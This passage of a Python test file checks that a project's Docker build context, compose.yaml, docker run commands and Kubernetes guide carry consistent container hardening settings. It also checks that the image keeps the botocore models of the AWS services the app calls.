    ``tests/image_checks.py`` in the image (ADR 0161), so the filter holds it
    and each module of ``tests`` that it imports."""
    text = (REPO_ROOT / ".github/workflows/image.yml").read_text(encoding="utf-8")
    files = {
        "Dockerfile",
        ".dockerignore",
        ".github/workflows/image.yml",
        *closure_files(REPO_ROOT / "tests" / "image_checks.py"),
    }
    expected = files | {
        path if (REPO_ROOT / path).is_file() else f"{path}/**" for path in CONTEXT
    }

    assert sorted(workflow_paths(text, event)) == sorted(expected)


def test_each_literal_repo_root_path_of_the_image_code_is_in_the_context():
    """A literal chain of strings on ``REPO_ROOT`` or ``_REPO_ROOT``, such as
    ``REPO_ROOT / "examples" / "orders.md"``, in the code of the image,
    ``src`` and ``webapp``, names a file that the image must hold. So the
    context lets in that path or a folder above it.

    The test reads only such a literal chain. It does not read a path that
    the code builds in another way. For example,
    ``katra.frameworks.asvs.roster`` builds its lanes path from ``__file__``,
    and writes it only when it runs as a script.
    """
    named = {
        "/".join(re.findall(r'"([^"]+)"', match))
        for path in declared_subset(source_files(*PYTHON), NOT_THE_SERVICE)
        for match in re.findall(
            r'\b_?REPO_ROOT((?:\s*/\s*"[^"]+")+)', path.read_text(encoding="utf-8")
        )
    }
    outside = {
        path
        for path in named
        if not any(path == entry or path.startswith(f"{entry}/") for entry in CONTEXT)
    }

    assert named
    assert outside == set()


def test_the_only_ignore_file_of_the_build_is_the_dockerignore():
    """BuildKit reads ``<Dockerfile name>.dockerignore`` before
    ``.dockerignore``, so another ignore file would replace the one that the
    lint reads."""
    found = {path.name for path in held_files(*WHOLE_TREE)}

    assert {name for name in found if name.endswith(".dockerignore")} == {
        ".dockerignore"
    }


def test_each_default_path_of_the_install_is_in_the_context():
    """Each ``DEFAULT_*`` path of :mod:`katra.install_paths` names a file or a
    directory that the app reads at run time, so the context lets in that path
    or a folder above it.

    ``katra.frameworks.asvs.roster`` writes the rosters under
    ``frameworks/asvs/lanes``, which is under ``DEFAULT_FRAMEWORKS_DIR``.
    """
    named = {
        name: path.relative_to(REPO_ROOT).as_posix()
        for name, path in vars(install_paths).items()
        if name.startswith("DEFAULT_") and isinstance(path, Path)
    }
    outside = {
        name: path
        for name, path in named.items()
        if not any(path == entry or path.startswith(f"{entry}/") for entry in CONTEXT)
    }

    assert "DEFAULT_FRAMEWORKS_DIR" in named
    assert outside == {}


#: The volume of each directory of the final stage that keeps the state of the
#: app: the data directory of the job store and the settings directory.
STATE_VOLUMES = {
    "katra-data": "/home/katra/.local/share/katra",
    "katra-config": "/home/katra/.config/katra",
}

#: The memory limit of the container, in GiB, with no swap above it. The image
#: job fails where the peak memory of the app or of its run-time checks goes
#: above half of it.
MEMORY_GIB = 2

#: The limit on the tasks (processes and threads) of the container. The image
#: job fails where the peak task count of the app or of its run-time checks
#: goes above half of it.
PIDS_LIMIT = 1024

#: The run-time settings of the container, as the ``docker run`` flag and the
#: lines of ``compose.yaml`` of each: a root file system that nothing in the
#: container can write, no capability, no gain of privileges through a setuid
#: binary, a tmpfs for ``/tmp``, and the limits.
RUN_SETTINGS = {
    "--read-only": ("    read_only: true",),
    "--cap-drop ALL": ("    cap_drop:", "      - ALL"),
    "--security-opt no-new-privileges:true": (
        "    security_opt:",
        "      - no-new-privileges:true",
    ),
    "--tmpfs /tmp": ("    tmpfs:", "      - /tmp"),
    f"--memory {MEMORY_GIB}g": (f"    mem_limit: {MEMORY_GIB}g",),
    f"--memory-swap {MEMORY_GIB}g": (f"    memswap_limit: {MEMORY_GIB}g",),
    f"--pids-limit {PIDS_LIMIT}": (f"    pids_limit: {PIDS_LIMIT}",),
}

#: Each line of ``compose.yaml`` that is not blank and not a comment. The one
#: port publishes on the loopback address of the host only (ADR 0141).
COMPOSE = (
    "services:",
    "  katra:",
    "    build: .",
    "    image: katra-web",
    "    ports:",
    '      - "127.0.0.1:8000:8000"',
    "    volumes:",
    *(f"      - {name}:{path}" for name, path in STATE_VOLUMES.items()),
    *(line for lines in RUN_SETTINGS.values() for line in lines),
    "volumes:",
    *(line for name in STATE_VOLUMES for line in (f"  {name}:", f"    name: {name}")),
)

#: The lines of the Kubernetes pod of the guide that equal the run-time
#: settings, with the user of the image, the group of the volumes, the
#: default seccomp profile of the runtime, which Docker gives each container
#: (ADR 0165), and the mount of each persistent volume on the directory above
#: its state directory.
KUBERNETES_SETTINGS = (
    "runAsNonRoot: true",
    "runAsUser: 10001",
    "fsGroup: 10001",
    "fsGroupChangePolicy: OnRootMismatch",
    "seccompProfile:",
    "type: RuntimeDefault",
    "readOnlyRootFilesystem: true",
    "allowPrivilegeEscalation: false",
    'drop: ["ALL"]',
    f"memory: {MEMORY_GIB}Gi",
    *(f"mountPath: {path.rsplit('/', 1)[0]}" for path in STATE_VOLUMES.values()),
    "mountPath: /tmp",
    "medium: Memory",
)

#: Kubernetes has no limit on the tasks of one container: the kubelet sets a
#: limit for each pod.
KUBERNETES_TASK_LIMIT = (
    "The kubelet setting `podPidsLimit` sets the limit for each pod: set it"
    f" to {PIDS_LIMIT}."
)


def test_the_compose_file_holds_the_fixed_lines():
    lines = [
        line
        for line in _text(REPO_ROOT / "compose.yaml").splitlines()
        if line.strip() and not line.lstrip().startswith("#")
    ]

    assert lines == list(COMPOSE)


def docker_runs(text: str) -> list[str]:
    """Each ``docker run`` command of ``text``, with each line that ends in
    ``\\`` joined to the next line and each run of white space as one space."""
    joined = re.sub(r"\\\n", " ", text)
    return [
        " ".join(command.split()) for command in re.findall(r"docker run .*", joined)
    ]


@pytest.mark.parametrize("path", [".github/workflows/image.yml", "docs/First-Run.md"])
def test_each_docker_run_command_has_the_run_settings_of_the_compose_file(path):
    """The image job runs the image with the settings of ``compose.yaml``, and
    the guide gives them to each ``docker run`` command."""
    commands = docker_runs(_text(REPO_ROOT / path))
    missing = {
        command: [flag for flag in RUN_SETTINGS if f" {flag} " not in command]
        for command in commands
    }

    assert commands
    assert {command: flags for command, flags in missing.items() if flags} == {}


def test_the_guide_gives_the_run_settings_for_kubernetes():
    """The one YAML block of the guide holds each line of the pod, and the
    sentence after it gives the task limit."""
    text = _text(REPO_ROOT / "docs/First-Run.md")
    (block,) = code_blocks(text, "yaml")
    lines = {line.strip().removeprefix("- ") for line in block.splitlines()}

    assert [line for line in KUBERNETES_SETTINGS if line not in lines] == []
    assert KUBERNETES_TASK_LIMIT in " ".join(text.split())


def test_the_compose_file_keeps_each_state_directory_of_the_image():
    assert set(STATE_VOLUMES.values()) <= set(_IMAGE_USER.split())


#: The methods of boto3 and botocore that start a client of an AWS service,
#: and so load the model of the service.
_CLIENT_METHODS = frozenset({"client", "resource", "create_client"})


def _service_name(node: ast.Call) -> str | None:
    """The service of a call that starts a client: the first argument or the
    keyword ``service_name``, as a constant string."""
    named = [word.value for word in node.keywords if word.arg == "service_name"]
    match [*node.args[:1], *named]:
        case [ast.Constant(value=str() as service)]:
            return service
    return None


def _aws_services() -> set[str]:
    """Each AWS service that the app starts a client for, in each shape:
    ``<x>.client("<service>")``, ``<x>.resource(service_name="<service>")``
    and ``<x>.create_client("<service>")``."""
    return {
        service
        for path in source_files(*PYTHON)
        for node in ast.walk(parse(path))
        if isinstance(node, ast.Call)
        and isinstance(node.func, ast.Attribute)
        and node.func.attr in _CLIENT_METHODS
        and (service := _service_name(node)) is not None
    }


@pytest.mark.parametrize(
    "call",
    [
        'session.client("kms")',
        'session.client(service_name="kms")',
        'boto3.resource("kms")',
        'session.create_client("kms", region_name="x")',
    ],
)
def test_the_scan_reads_each_shape_of_a_client_call(call):
    node = ast.parse(call, mode="eval").body

    assert isinstance(node, ast.Call)
    assert _service_name(node) == "kms"


def test_the_image_keeps_the_model_of_each_aws_service_that_the_app_calls():
    """A client of an AWS service loads its botocore model, so the image
    keeps the folder of each service that the app makes a client for
    (ADR 0161)."""
    match read_cuts(REPO_ROOT / "pyproject.toml")["botocore/data"]:
        case {"keep": dict() as keep}:
            assert {"s3", "rds"} <= _aws_services() <= set(keep)
        case entry:
            pytest.fail(f"botocore/data has no keep table: {entry!r}")
